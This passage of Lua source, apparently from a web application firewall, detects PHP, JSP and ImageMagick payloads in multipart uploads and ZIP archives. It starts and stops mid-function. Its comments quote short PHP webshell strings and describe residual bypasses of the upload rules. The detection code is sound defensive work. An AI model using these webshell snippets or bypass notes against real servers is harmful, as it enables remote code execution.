      if lb:find("^%.pht", p) then at_end(p + 3); then_nonword(p + 4) end
      if lb:find("^%.phar", p) or lb:find("^%.phps", p) then at_end(p + 4); then_nonword(p + 5) end
    elseif lb:find("^%.htaccess", p) or lb:find("^%.user%.ini", p) then
      at_end(p + 8); then_nonword(p + 9)
    end
    if T < math.huge then ms[#ms + 1] = p; ts[#ts + 1] = T end
    p = lb:find("%.[phu]", p + 1)
  end
  for k = #ts - 1, 1, -1 do
    if ts[k + 1] < ts[k] then ts[k] = ts[k + 1] end
  end
  return function(a, b)
    local m = tail[b]
    if m and m >= a then return true end
    local lo, hi = 1, #ms
    while lo <= hi do
      local mid = math.floor((lo + hi) / 2)
      if ms[mid] < a then lo = mid + 1 else hi = mid - 1 end
    end
    return lo <= #ms and ts[lo] <= b
  end
end
_M._zip_bad_index = zip_bad_index          -- exposed for the equivalence test
_M._zip_entry_bad_ext = _zip_entry_bad_ext

local arch_body, arch_ct, arch_res
function _M.detect_upload_archive_php(body, headers)
  if not body or body == "" then return nil end
  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")
  if not has(ct, "multipart/form-data") then return nil end

  -- 414 and the SP Page Builder rule (10014) scan the same body: the last
  -- result is kept (strings are interned: the key test is a pointer compare).
  if body == arch_body and ct == arch_ct then return arch_res end

  local blen = #body
  local bad                                  -- zip_bad_index(lower(body)), on first use

  -- sig: 4-byte ZIP header magic. len_off/name_off: byte offsets (from the 'P')
  -- of the 2-byte LE filename length and the filename itself.
  -- Every header in the body is read, each name in O(log n) (zip_bad_index),
  -- and the body is bounded by waf_body_max_len. An iteration cap (512 until
  -- 2026-10-09) let 512 decoy `PK\3\4` bytes in a field before the real zip
  -- hide its entries.
  local function scan(sig, len_off, name_off)
    local pos = body:find(sig, 1, true)
    while pos do
      local a, b = body:byte(pos + len_off), body:byte(pos + len_off + 1)
      if a and b then
        local nlen = a + b * 256
        local a, z = pos + name_off, pos + name_off + nlen - 1
        if nlen > 0 and nlen <= 512 and z <= blen then
          bad = bad or zip_bad_index(lower(body))
          if bad(a, z) then
            local raw = body:sub(a, z)
            local hit = _zip_entry_bad_ext(lower(raw))
            if hit then return hit, raw end
          end
        end
      end
      pos = body:find(sig, pos + 4, true)
    end
    return nil
  end

  local hit, name = scan("PK\3\4", 26, 30)   -- local file header
  if not hit then hit, name = scan("PK\1\2", 28, 46) end  -- central directory
  arch_body, arch_ct = body, ct
  arch_res = hit and ("ZIP_" .. hit .. ":" .. lower(name):sub(1, 64)) or nil
  return arch_res
end

-- The same for rule 414: ZIP_PHP:<name> = ZIP_PHP.
function _M.upload_archive_kind(tag)
  return tag and tag:match("^ZIP_%u+") or tag
end

-- A bare `<?=` PHP short-echo opener is only three bytes (`3C 3F 3D`) and
-- collides with the high-entropy byte stream of legitimate binary uploads.
-- A product photo (JPEG / WebP / PNG) statistically contains that sequence
-- roughly once per ~16 MB of image data, which fired UPLOAD_PHP_TAG (rule
-- 402) and POLYGLOT_DEEP_* (rule 432) on innocent e-shop image uploads.
-- (2026-06-04 e-vafeiadis.gr report: the same product save alternated 200 /
-- 403 across retries — proof the trigger was image *content*, not the
-- request shape; the admin was uploading WebP product photos.)
--
-- A real short-echo tag is always immediately followed by a PHP expression:
-- a variable / superglobal (`$`), a backtick exec, a quoted string, a
-- parenthesised expression, or a function call (`name(`). Requiring that
-- context keeps every short-tag webshell shape while making the opener
-- binary-safe. The 5-byte `<?php` opener needs no such guard — it is rare
-- enough in binary that the codebase already treats it as a safe marker
-- (see rule 432: "Legit binary files never contain `<?php`").
--
-- `s` MUST already be lowercased (matches both detector call sites).
-- After `<?=` PHP skips whitespace, comments (`/* … */`; `# …` / `// …` to a
-- CR, an LF or a `?>`; `#[` in operand position is a PHP 8 attribute), `@`
-- and a leading `\` (a namespaced name). What follows must open like PHP code:
-- a variable, a backtick exec, a quoted string, `(`, `[`, a heredoc `<<<`, a
-- call `name(` (namespaced, comments allowed before the `(`) or `Name::`, an
-- attribute, or one of the constructs below. That keeps the 3-byte opener
-- binary-safe. It may also be reached through an expression of operands that
-- are not code by themselves (a number, a constant, a string, a cast, a
-- bracketed group) joined by unary and binary operators: `0||f(…)`,
-- `true?f(…):1`, `PHP_EOL.''./**/f(…)`, `!(int)f(…)`. Past such an operator
-- only real code counts (a variable, a backtick, a call, a construct, a `"…"`
-- string that interpolates): template text quoted in a ticket,
-- `<?= DEBUG ? "on" : "off" ?>`, is no webshell; nor is `<?= BASE_URL ?>">`,
-- where `?>` ends the tag (it is never an operator). After a `;` a statement
-- starts: anything but the end of the tag counts. A name that starts with `_`
-- (`__(`, `_e(`, gettext's `_(`) is a call only with `open_tag`; under 402,
-- which reads text fields too, its arguments are read as operands instead:
-- `<?= __('Login') ?>` is not code, `<?=_(system(…))` is. An expression
-- still unresolved after SE_STEPS operands counts as code (fail closed: no
-- random bytes or ticket text get there).
--
-- The `<?` short open tag is read only with `open_tag` (file bytes, rule 415:
-- a support ticket quoting `<? echo $x ?>` is no webshell either) and held
-- tighter (whitespace, `@` / `\` / comments / `;` / braces, then a variable, a
-- construct or a call `name(`): it is two bytes. PHP whitespace only (space,
-- tab, CR, LF; not Lua's %s). The comment ends are found once per string and
-- binary-searched (a later opener can sit inside an earlier one's comment),
-- and the skips, expression reads, short-tag reads, strings and what follows an
-- operand are memoized by where they land.
local SHORT_ECHO_WORDS = {
  echo = true, print = true, new = true, eval = true, include = true, include_once = true,
  require = true, require_once = true, exit = true, die = true, clone = true, throw = true,
}
local SHORT_OPEN_CONTROL = { ["if"] = true, ["for"] = true, ["while"] = true, foreach = true, switch = true }
local PHP_CASTS = {
  int = true, integer = true, string = true, bool = true, boolean = true, float = true,
  double = true, real = true, array = true, object = true, binary = true, unset = true,
}
-- The first entry >= q of a sorted list (nil when none).
local function first_at_or_after(list, q)
  local lo, hi = 1, #list
  while lo <= hi do
    local mid = math.floor((lo + hi) / 2)
    if list[mid] < q then lo = mid + 1 else hi = mid - 1 end
  end
  return list[lo]
end
local SE_OP = "^[%?:%.%%%+%-%*/|&%^<>=,!~;][%?:%.%%%+%-%*/|&%^<>=,!~;]?[%?:%.%%%+%-%*/|&%^<>=,!~;]?()"
local SE_STEPS = 24
local function has_php_short_echo(s, open_tag)
  if not s or s == "" then return false end
  local n = #s
  local closes, ends               -- `*/` starts; CR / LF / `?>` positions (lazy)
  local skip_memo = { {}, {} }     -- [lead and 1 or 2][landing] = result (false: to the end)
  local expr_memo = {}             -- [pos * 2 + chained] = result
  local open_memo = {}             -- [landing * 2 + glued] = result
  local start_memo = {}            -- the same behind the empty statements
  local behind_memo = {}           -- [landing] = operand_end's answer
  local quote_memo = { {}, {} }    -- [' and "][quote or backslash] = the closing quote (false: none)
  local vars                       -- where a "…" string puts a value in (lazy)
  local function ws(c) return c == " " or c == "\t" or c == "\r" or c == "\n" end
  -- Whitespace and comments from i; with `lead` (operand position), also `@`
  -- and `\`, and `#[` is an attribute, not a comment. The index after them,
  -- or nil when a comment runs to the end.
  local function skip(i, lead)
    local memo, landed, res = skip_memo[lead and 1 or 2], {}, nil
    while true do
      local m = memo[i]
      if m ~= nil then res = m; break end
      landed[#landed + 1] = i
      i = s:match(lead and "^[ \t\r\n@\\]*()" or "^[ \t\r\n]*()", i)
      local c, c2 = s:sub(i, i), s:sub(i + 1, i + 1)
      if c == "/" and c2 == "*" then
        if not closes then
          closes = {}
          local k = s:find("*/", 1, true)
          while k do closes[#closes + 1] = k; k = s:find("*/", k + 1, true) end
        end
        local e = first_at_or_after(closes, i + 2)
        if not e then res = false; break end
        i = e + 2
      elseif (c == "#" and not (lead and c2 == "[")) or (c == "/" and c2 == "/") then
        if not ends then
          ends = {}
          local k = s:find("[\r\n?]", 1)
          while k do
            if s:byte(k) ~= 63 or s:byte(k + 1) == 62 then ends[#ends + 1] = k end
            k = s:find("[\r\n?]", k + 1)
          end
        end
        local e = first_at_or_after(ends, i + 1)
        if not e then res = false; break end
        i = (s:byte(e) == 63) and e or e + 1   -- `?>` ends the comment and the tag
      else
        res = i; break
      end
    end
    for _, p in ipairs(landed) do memo[p] = res end
    return res or nil
  end
  -- The closing quote of the string opening at i (escapes honoured), or nil.
  local function string_end(i)
    local single = s:sub(i, i) == "'"
    local pat = single and "['\\]" or '["\\]'
    local memo, landed, res = quote_memo[single and 1 or 2], {}, false
    local j = i + 1
    while true do
      local k = s:find(pat, j)
      if not k then break end
      if memo[k] ~= nil then res = memo[k]; break end
      landed[#landed + 1] = k
      if s:byte(k) ~= 92 then res = k; break end
      j = k + 2
    end
    for _, k in ipairs(landed) do memo[k] = res end
    return res or nil
  end
  -- Does the "…" string from i to its closing quote at e hold `$name`, `${`
  -- or `{$`?
  local function interpolates(i, e)
    if not vars then
      vars = {}
      local k = s:find("$", 1, true)
      while k do
        if s:sub(k - 1, k - 1) == "{" then vars[#vars + 1] = k - 1 end
        if s:find("^[%a_{]", k + 1) then vars[#vars + 1] = k end
        k = s:find("$", k + 1, true)
      end
    end
    local p = first_at_or_after(vars, i + 1)
    return p ~= nil and p + 1 < e
  end
  local function heredoc_at(i) return s:find("^<<<[ \t]*['\"]?[%a_]", i) ~= nil end
  -- What follows an operand that ends before j: closing brackets, then a
  -- binary operator (up to three characters, or and / or / xor), cut before a
  -- comment or a heredoc it ran into. An index `[` is read into; a `(` after an
  -- operand calls it. true: code; false: the expression ends; a number: where
  -- the next operand is to come.
  local function operator_at(j)
    local cj = s:sub(j, j)
    if cj == "(" then return true end
    if cj == "[" then return j + 1 end
    local o = s:match(SE_OP, j)
    if not o then
      local w, wo = s:match("^([%a_][%w_]*)()", j)
      return (w == "and" or w == "or" or w == "xor") and wo
    end
    if s:sub(j, o - 1):find("?>", 1, true) then return false end  -- the tag ends
    for p = j, o - 1 do
      local two = s:sub(p, p + 1)
      if two == "/*" or two == "//" or s:sub(p, p + 2) == "<<<" then o = p; break end
    end
    if o == j then return heredoc_at(j) end
    local sc = s:sub(j, o - 1):find(";", 1, true)
    if sc then                                      -- a statement starts
      local r = skip(j + sc, true)
      return r ~= nil and r <= n and s:sub(r, r + 1) ~= "?>"
    end
    return o
  end
  local function operand_end(j)
    local landed, res = {}, false
    j = skip(j, false)
    while j do
      if behind_memo[j] ~= nil then res = behind_memo[j]; break end
      landed[#landed + 1] = j
      local c = s:sub(j, j)
      if c ~= ")" and c ~= "]" then res = operator_at(j); break end
      j = skip(j + 1, false)
    end
    for _, k in ipairs(landed) do behind_memo[k] = res end
    return res
  end
  local function expr_at(i)
    local chained, keys, res = false, {}, nil
    for _ = 1, SE_STEPS do
      i = skip(i, true)
      if not i or i > n then res = false; break end
      local key = i * 2 + (chained and 1 or 0)
      if expr_memo[key] ~= nil then res = expr_memo[key]; break end
      keys[#keys + 1] = key
      local c = s:sub(i, i)
      local j                                         -- the end of an operand
      if c == "$" or c == "`" or c == "#" then res = true; break end   -- `#`: an attribute
      if c == "!" or c == "~" or c == "-" or c == "+" then
        i = s:match("^[!~%-%+]+()", i)                -- unary operators
        chained = true
      elseif c == "(" or c == "[" then
        if not chained then res = true; break end
        local w, ce = s:match("^%([ \t]*([%a]+)[ \t]*%)()", i)
        i = (w and PHP_CASTS[w]) and ce or i + 1      -- a cast, or read into the group
      elseif c == "<" then
        res = heredoc_at(i); break
      else
        if c == "'" or c == '"' then
          if not chained then res = true; break end
          local e = string_end(i)
          if not e then res = false; break end
          if c == '"' and interpolates(i, e) then res = true; break end
          j = e + 1
        else
          -- A number, or a name: a construct, a call, `Name::`, or a constant.
          j = s:match("^%.?%d[%w%._]*()", i)
          if not j then
            local word
            word, j = s:match("^([%a_][%w_\\]*)()", i)
            if not word then res = false; break end
            if SHORT_ECHO_WORDS[word] then res = true; break end
            local k = skip(j, false)
            if not k then res = false; break end
            if s:sub(k, k) == "(" then
              if open_tag or word:byte(1) ~= 95 then res = true; break end
              j = nil; i = k + 1                    -- `_(…)` under 402: read its arguments
            elseif s:find("^::[%a_%$]", k) then
              res = true; break
            end
          end
        end
        if j then
          local o = operand_end(j)
          if o == true or o == false then res = o; break end
          i = o
        end
        chained = true
      end
    end
    if res == nil then res = true end                 -- SE_STEPS operands: fail closed
    for _, k in ipairs(keys) do expr_memo[k] = res end
    return res
  end
  local function short_open_at(i)      -- after `<?` (not `<?=`)
    -- Glued to the tag (`<?system(`, `<?$x=`), held tighter still: two
    -- random bytes after `<?` must not read as code (an ASCII variable name
    -- of two bytes, or one and `=` / `;` / `[` / `-`, a call name of three or a
    -- control keyword).
    local glued = not ws(s:sub(i, i))
    i = skip(i, true)
    if not i or i > n then return false end
    local key = i * 2 + (glued and 1 or 0)
    if open_memo[key] ~= nil then return open_memo[key] end
    local j = s:match("^[;{}]+()", i)                 -- empty statements, a block
    if j then
      j = skip(j, true)
      if not j or j > n then open_memo[key] = false; return false end
    else
      j = i
    end
    local start = j * 2 + (glued and 1 or 0)
    local res = start_memo[start]
    if res == nil then
      if s:find(glued and "^%$[%a_][%w_=;%[%-]" or "^%$[%$%a_\128-\255]", j) then
        res = true
      else
        local word, k = s:match("^([%a_][%w_]*)()", j)
        if not word then
          res = false
        elseif SHORT_ECHO_WORDS[word] then
          res = true
        elseif glued and #word < 3 and not SHORT_OPEN_CONTROL[word] then
          res = false
        else
          k = skip(k, false)
          res = k ~= nil and s:sub(k, k) == "("
        end
      end
      start_memo[start] = res
    end
    open_memo[key] = res
    return res
  end
  local pos = 1
  while true do
    local k = s:find("<?", pos, true)
    if not k then return false end
    if s:sub(k + 2, k + 2) == "=" then
      if expr_at(k + 3) then return true end
    elseif open_tag then
      if short_open_at(k + 2) then return true end
    end
    pos = k + 2
  end
end

-- [top-4b] Webshell / malicious content in uploaded file bytes.
-- Sources: uusec upload-file-content-filtering.lua + imagemagick-vulnerability.lua.
-- Scans the raw multipart body for PHP tags, JSP tags, and ImageMagick MVG
-- injection patterns.  Only fires on multipart/form-data.
-- Note: detect_php_webshell_body already covers direct PHP POSTs; this rule
-- adds coverage for files disguised with a different Content-Type / extension.
-- Any `<?` but an XML-style processing instruction PHP cannot parse (s
-- lowercased): rule 402's opener next to a superglobal in a file part (see
-- detect_upload_content). Exempt is `<?NAME WS attr=` for the PIs real files
-- carry (an XML declaration, a stylesheet, XMP's xpacket, Office's
-- mso-application): two identifiers in a row are a parse error under
-- short_open_tag, so nothing in the file runs. A bare `<?xml` prefix is not
-- exempt: `<?xml:system($_GET[c]);` is a goto label and runs. `==` / `=>`
-- after the attribute are not exempt either (`<?xml and-a==1;` parses).
local PI_NAMES = { "xml", "xml%-stylesheet", "xpacket", "mso%-application" }
local function is_inert_pi(s, k)
  for _, n in ipairs(PI_NAMES) do
    local e = select(2, s:find("^<%?" .. n .. "%s+[%a_][%w_:%-]*%s*=", k))
    if e then
      local c = s:sub(e + 1, e + 1)
      if c ~= "=" and c ~= ">" then return true end
    end
  end
  return false
end
local function php_open_tag_loose(s)
  local k = 1
  while true do
    k = s:find("<?", k, true)
    if not k then return false end
    if not is_inert_pi(s, k) then return true end
    k = k + 2
  end
end

-- Rule 402 reads only a body whose Content-Type (its first non-empty line)
-- says multipart/form-data. Its call site asks too: the native engine's answer
-- is compared only on these.
function _M.upload_content_applies(headers)
  headers = headers or {}
  return has(lower(headers["content-type"] or headers["Content-Type"] or ""), "multipart/form-data")
end

function _M.detect_upload_content(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  if not _M.upload_content_applies(headers) then return nil end

  local b = lower(cap(body, CFG.max_scan_len))

  -- `<?php` matched bare (binary-safe); `<?=` requires PHP-expression context
  -- so it can't fire on a stray 3-byte collision inside a real image upload.
  if has(b, "<?php") or has_php_short_echo(b) then return "UPLOAD_PHP_TAG" end
  if has(b, "<jsp:")                          then return "UPLOAD_JSP_TAG" end

  -- The opener is any `<?` but an inert XML-style PI (php_open_tag_loose):
  -- not the strict has_php_short_echo
  -- (415's "random bytes must not read as code" test), which rejects valid
  -- short-tag shells (`<?`$_GET[c]`;`, `<?('sys'.'tem')($_GET[c]);`); the
  -- superglobal in the same part already rules out a binary collision.
  -- PHP superglobals inside FILE content, next to a PHP opener the checks
  -- above do not read (the `<?` short open tag, `<script language="php">`):
  -- a short-tag webshell. Only the bytes of file parts (a `filename=`, as PHP
  -- registers them) within the window are read, and only with that opener in
  -- the same part: a ticket text field, or an attached log or note, that
  -- mentions `$_POST` cannot run as PHP, and rule 402 is block +
  -- autoblock-armed (edge Lua sweep 2026-10-09). The `<?php` / `<?=` checks
  -- above still read the whole window.
  for _, f in ipairs(php_file_parts(body, php_content_type(headers))) do
    local fs, fe = f[2], f[3]
    if fs > CFG.max_scan_len then break end
    if fe > CFG.max_scan_len then fe = CFG.max_scan_len end
    local part = lower(body:sub(fs, fe))
    if (has(part, "$_get")    or has(part, "$_post")   or has(part, "$_request")
        or has(part, "$_files") or has(part, "$_server") or has(part, "$_cookie"))
       and (php_open_tag_loose(part) or part:find("<script%s+language%s*=%s*['\"]?php")) then
      return "UPLOAD_PHP_SUPERGLOBAL"
    end
  end

  -- ImageMagick MVG / SVG command injection (ImageTragick)
  if has(b, "push graphic-context") then return "UPLOAD_IMAGEMAGICK_MVG" end

  return nil
end

-- Rule 426: JSP or ImageMagick MVG code anywhere in an uploaded file, in the
-- bytes the Lua has (32 KB). The Lua twin of 426 in configs/cfm-waf.rules, whose
-- legs run in this order; cfm-edge's engine reads the rest of the file. Returns
-- the tag and the file's extension (a-z0-9, up to 8; "none"). PHP is 402's,
-- 415's and 418's.
_M.WHOLE_NEEDLES = {
  { "<jsp:",                "WHOLE_JSP_TAG" },
  { "push graphic-context", "WHOLE_IMAGEMAGICK_MVG" },
}
function _M.detect_upload_content_whole(body, headers)
  if not body or body == "" then return nil end
  headers = headers or {}
  if not _M.upload_content_applies(headers) then return nil end
  local lc = lower(body)
  local parts
  for _, w in ipairs(_M.WHOLE_NEEDLES) do
    if has(lc, w[1]) then
      parts = parts or php_file_parts(body, php_content_type(headers))
      for _, f in ipairs(parts) do
        if has(lc:sub(f[2], f[3]), w[1]) then  -- never a find past the part: quadratic
          local ext = lower(f[1] or ""):match("%.([%w]+)$")
          return w[2], ext and ext:sub(1, 8) or "none"
        end
      end
    end
  end
  return nil
end

-- How rule 426 read a request, for its kind=waf_parity lines (as
-- upload_content_why below, whose ct, ctl, ctl1, len, files and joined these
-- are). Then, for the first file part holding each word: jsp / mvg
-- <n>@<start>/<fn>/<name>/<arc>, where empty, bad and arc are the expected
-- disagreements: a part PHP stores under no filename, one it refuses by its (or
-- an earlier file's) name, an archive by its first bytes, which the engine skips
-- unless its name is a script's.
_M.ARCHIVE_MAGIC = { "pk\003\004", "pk\005\006", "pk\007\008", "\031\139", "bzh", "\253" .. "7zxz", "rar!", "7z\188\175" }
function _M.upload_content_whole_why(body, headers)
  local lc, at, refused, files = lower(body), {}, false, 0
  local joined = each_multipart_field(body, php_content_type(headers), nil, function(fname, name, s, e)
    files = files + 1
    refused = refused or not mp_upload_name_ok(name)
    local part
    for i, w in ipairs(_M.WHOLE_NEEDLES) do
      if not at[i] and has(lc, w[1]) then
        part = part or lc:sub(s, e)
        if has(part, w[1]) then
          local arc = "no"
          for _, m in ipairs(_M.ARCHIVE_MAGIC) do if part:sub(1, #m) == m then arc = "arc" end end
          at[i] = files .. "@" .. s .. "/" .. (fname == "" and "empty" or "set") .. "/" .. (refused and "bad" or "ok") .. "/" .. arc
        end
      end
    end
  end)
  local out = _M.upload_why_head(body, headers, files, joined)
  if at[1] then out[#out + 1] = "jsp:" .. at[1] end
  if at[2] then out[#out + 1] = "mvg:" .. at[2] end
  return table.concat(out, ",")
end

-- How rule 402 read a request, for the kind=waf_parity line of a disagreement
-- with the native engine (cfm_waf.lua native_parity): numbers and fixed words,
-- never the body's bytes. What tells an expected disagreement from a bug
-- (cfm-edge NATIVE-WAF.md "Where the twins can disagree"):
--   ct       form | other: is the media type multipart/form-data, as the Lua
--            joins the lines (other: PHP opens no part, and the engine has no
--            file). With ctl1:empty, PHP reads none, whatever this says.
--   ctl      Content-Type lines; ctl1:empty when the first is empty (the Lua
--            reads the next one, the engine the first)
--   len      bytes of the body the Lua had
--   files    file parts the Lua read, any reading; joined:1 when it joined
--            several readings of one body (php_multipart_joined)
--   php, short, jsp, mvg   where the literal stands in the first 2 KB (short:
--            a `<?=` that is code, no place); absent = not there
--   part     the file part whose superglobal leg hits: <n>@<start>, then what
--            would make PHP not store it: fn:empty (no filename), name:bad (it,
--            or a file before it, has a name PHP refuses). A part over
--            max_file_uploads shows as a high <n>.
function _M.upload_why_head(body, headers, files, joined)
  local out = {}
  local function add(k, v) out[#out + 1] = k .. ":" .. v end
  add("ct", php_media_type(php_content_type(headers)) == "multipart/form-data" and "form" or "other")
  local lines = headers["content-type"] or headers["Content-Type"]
  add("ctl", type(lines) == "table" and #lines or 1)
  if type(lines) == "table" and lines[1] == "" then add("ctl1", "empty") end
  add("len", #body)
  add("files", files)
  add("joined", joined and 1 or 0)
  return out
end
function _M.upload_content_why(body, headers)
  headers = headers or {}
  local ct = php_content_type(headers)
  local max = CFG.max_scan_len
  local files, refused, hit = 0, false, nil
  local joined = each_multipart_field(body, ct, nil, function(fname, name, s, e)
    files = files + 1
    refused = refused or not mp_upload_name_ok(name)
    if hit or s > max then return end
    local part = lower(body:sub(s, math.min(e, max)))
    for _, g in ipairs({ "$_get", "$_post", "$_request", "$_files", "$_server", "$_cookie" }) do
      if has(part, g) and (php_open_tag_loose(part) or part:find("<script%s+language%s*=%s*['\"]?php")) then
        hit = files .. "@" .. s .. ",fn:" .. (fname == "" and "empty" or "set") .. ",name:" .. (refused and "bad" or "ok")
        return
      end
    end
  end)
  local out = _M.upload_why_head(body, headers, files, joined)
  local function add(k, v) out[#out + 1] = k .. ":" .. v end
  local b = lower(cap(body, max))
  for _, w in ipairs({ { "php", "<?php" }, { "jsp", "<jsp:" }, { "mvg", "push graphic-context" } }) do
    local at = b:find(w[2], 1, true)
    if at then add(w[1], at) end
  end
  if has_php_short_echo(b) then add("short", 1) end
  if hit then add("part", hit) end
  return table.concat(out, ",")
end

-- Rule 415 — the PHP / JSP openers of rule 402, in the uploaded FILES past the
-- part of the body 402 reads (its first max_scan_len bytes, 2 KB): a webshell
-- after 2 KB of image data, or in a second file, went unseen. Also the `<?`
-- short open tag (`<? echo …`), which 402 does not read: it scans text fields
-- too. Only file parts (a `filename=`, as PHP registers them:
-- each_multipart_field) are read, each from its start, to the multipart body
-- budget, and only for the openers — not 402's superglobal words, which
-- ticket and forum text fields carry. Ships logonly (burn-in):
-- these bytes were never scanned before, and a text attachment quoting PHP
-- would be a 6 h autoblock at block.
-- One exception, on Roundcube's attachment upload only (bf415_webmail_upload:
-- a cPanel proxy host, the raw path `/cpsess<N>/3rdparty/roundcube/`, and
-- `_action=upload`; behind a cPanel session, attachments outside every
-- docroot): a binary file (its
-- own first bytes: a PDF, an image, audio / video, an Office or RTF document)
-- whose only match is the short open tag (`<?` / `<?=` with code-like bytes
-- after it, never `<?php`) does not count. Compressed data spells `<? x(` by
-- chance: a PDF attached there was blocked three times on qualityweb
-- (2026-12-18). The same holds on WordPress's media upload
-- (bf415_wp_media_upload, 2026-12-21: a WebP product photo on beprincess.gr)
-- for a file under a media extension, and on both only when no `<?` in the
-- file opens a plain-text statement that runs something (bf415_shell_like).
-- Everywhere else 415 is unchanged. Two wider waivers were
-- reviewed and dropped (2026-12-19): one read from cfm-edge's facts (their
-- short-tag check is narrower, and a decoy file could vouch for the shell),
-- one keyed on the bytes holding no superglobal or shell call (a `<?=` shell
-- built from getenv() / getallheaders() avoids any such list, and the sender
-- picks the magic bytes).
do -- own scope: the main chunk is at LuaJIT's 200-local limit
-- The part's own first bytes say a binary format (lowercased, as 415 reads).
local BF415_MAGIC = {
  "%pdf-", "\255\216\255", "\137png", "gif8", "riff", "ii*\0", "mm\0*",
  "\0\0\1\0", "\208\207\017\224", "{\\rtf", "id3", "flac", "oggs",
  "\026e\223\163",
}
local function bf415_binary_magic(part)
  for i = 1, #BF415_MAGIC do
    local m = BF415_MAGIC[i]
    if part:sub(1, #m) == m then return true end
  end
  -- ISO media (mp4, mov, heif): `ftyp` at offset 4
  return part:sub(5, 8) == "ftyp"
end
-- Roundcube's attachment upload, read where it can only be Roundcube (third
-- review): a cpanel. / whm. / webmail. proxy host (xss_is_panel_host, as rule
-- 302's cPanel carve-out: on any other vhost a POST to /cpsess1/... boots
-- that site's front controller and its plugins read $_POST); the RAW path
-- ($request_uri before `?`), exactly, with no `%`, `//` or dot segment
-- (nginx's $uri decodes and merges them: `/x/up.php/..%2f..%2fcpsess1/...`);
-- and the upload action as a whole query parameter. Residual: with
-- proxysubdomainsoverride=1 a tenant's own webmail.<domain> site can be an
-- app (as for 302).
local function bf415_webmail_upload(raw_uri, args, host)
  if type(raw_uri) ~= "string" then return false end
  local path = raw_uri:match("^[^?]*")
  if not path:match("^/cpsess%d+/3rdparty/roundcube/") then return false end
  if path:find("%", 1, true) or path:find("//", 1, true)
     or path:find("/%.%.?/") or path:find("/%.%.?$") then return false end
  if not xss_is_panel_host(host) then return false end
  local a = args or ""
  return (a:match("^_action=upload%f[&%z]") or a:match("&_action=upload%f[&%z]")) ~= nil
end

-- WordPress's media upload (`/wp-admin/async-upload.php`, at the root or under
-- one directory), on the RAW path exactly: no `%`, `//` or dot segment, and in
-- the shape WordPress's uploader sends it: a `wordpress_logged_in_*` cookie, a
-- `_wpnonce` field and the file in the `async-upload` field. WordPress refuses
-- it without a logged-in user who may upload files (auth_redirect, then
-- current_user_can('upload_files')), and keeps a file only under an allowed
-- media extension. beprincess.gr (mars, 2026-12-16): an admin's WebP product
-- photo was refused four times in five minutes. Residual (review 2026-12-21):
-- the edge cannot tell that the vhost runs WordPress. On a site whose front
-- controller takes every path and stores uploads without a login, a sender
-- who forges this shape and knows bf415_shell_like gets a short-tag file past
-- 415 (`<?php` still blocks); the shape only keeps the waiver off requests
-- not aimed at it.
local function bf415_wp_media_upload(raw_uri, body, ct, headers)
  if type(raw_uri) ~= "string" then return false end
  local path = raw_uri:match("^[^?]*")
  if not (path == "/wp-admin/async-upload.php"
          or path:match("^/[%w_%-]+/wp%-admin/async%-upload%.php$")) then
    return false
  end
  local ck = lower(header_string(headers["cookie"] or headers["Cookie"]))
  if not has(ck, "wordpress_logged_in_") then return false end
  local _, names = php_multipart_parse(body, ct)
  return names["async-upload"] == true and names["_wpnonce"] == true
end
local BF415_WP_MEDIA_EXT = {
  jpg = true, jpeg = true, jpe = true, png = true, gif = true, webp = true, avif = true,
  heic = true, heif = true, ico = true, tif = true, tiff = true, pdf = true,
  mp3 = true, m4a = true, ogg = true, oga = true, wav = true, flac = true,
  mp4 = true, m4v = true, mov = true, webm = true, ogv = true, mkv = true,
  doc = true, xls = true, ppt = true, rtf = true,
}
-- Does any `<?` in the part open a statement that runs something, in plain
-- text? From the opener: printable bytes (or tab / CR / LF) holding a `;`, or
-- ended by `?>`, and a `(` or a backtick (a call, a variable function, an
-- exec) or include / require, before the first other byte. Every short-tag
-- shell the reviews wrote does (`<?$a=$_COOKIE;$a[0]($a[1]);`,
-- `<?=`{${'HTTP_X'}}`;…`); chance bytes in compressed data do not: in 4 GB of
-- random bytes behind a WebP header, 40 parts tripped the short-tag read, and
-- none of them had one (the longest printable run after the opener: 10
-- bytes). It does not hold against a sender who knows it (a high byte in a
-- string before the call), so it waives only on the upload endpoints that
-- already need a login (Roundcube's, WordPress's media) and only for a file
-- whose own bytes say a binary format. At most 64 openers are read; past
-- that the part counts (fail closed).
local BF415_SHELL_OPENERS = 64
local function bf415_shell_like(part)
  local i, seen = 1, 0
  while true do
    local p = part:find("<?", i, true)
    if not p then return false end
    seen = seen + 1
    if seen > BF415_SHELL_OPENERS then return true end
    local q, lim = p + 2, math.min(#part, p + 257)
    local term, exec = false, false
    while q <= lim do
      local c = part:byte(q)
      if c == 63 and part:byte(q + 1) == 62 then term = true; break end
      if not ((c >= 32 and c <= 126) or c == 9 or c == 10 or c == 13) then break end
      if c == 59 then term = true
      elseif c == 40 or c == 96 then exec = true end
      q = q + 1
    end
    if term then
      local t = part:sub(p, q)
      if exec or has(t, "include") or has(t, "require") then return true end
    end
    i = p + 2
  end
end

-- The tag of the first file that counts, or nil. The second value is for the
-- comparison with the native engine alone, in its word: UPLOAD_PHP_TAG_CHANCE
-- when only chance put that file's short tag there (a binary file, no
-- statement), or, after a nil, that of a file the exception above let go.
function _M.detect_upload_content_deep(body, headers, raw_uri, args, host)
  if not body or body == "" then return nil end
  headers = headers or {}
  local ct = php_content_type(headers)
  if not has(lower(ct), "multipart/form-data") then return nil end
  local limit = body_budget(headers)
  local webmail = bf415_webmail_upload(raw_uri, args, host)
  local wpmedia = not webmail and bf415_wp_media_upload(raw_uri, body, ct, headers)
  local let_go
  for _, f in ipairs(php_file_parts(body, ct)) do
    local s, e = f[2], f[3]
    if s > limit then break end
    if e > limit then e = limit end
    -- Every file part, from its START: an opener inside 402's window with its
    -- code padded past the edge (`<?=` + blanks) is seen whole, and the `<?`
    -- short open tag, which 402 leaves alone, is read in file bytes here.
    local part = lower(body:sub(s, e))
    -- The tag carries the file's extension (a-z0-9, up to 8; "none"): the
    -- burn-in's two misses on the fleet were admin media uploads whose file
    -- the log could not name, so no promotion or carve-out could be decided.
    local ext = lower(f[1] or ""):match("%.([%w]+)$")
    ext = ext and ext:sub(1, 8) or "none"
    if has(part, "<?php") then return "UPLOAD_PHP_TAG_DEEP:" .. ext end
    if has_php_short_echo(part, true) then
      local chance = bf415_binary_magic(part) and not bf415_shell_like(part)
                     and "UPLOAD_PHP_TAG_CHANCE" or nil
      if not (chance and (webmail or (wpmedia and BF415_WP_MEDIA_EXT[ext]))) then
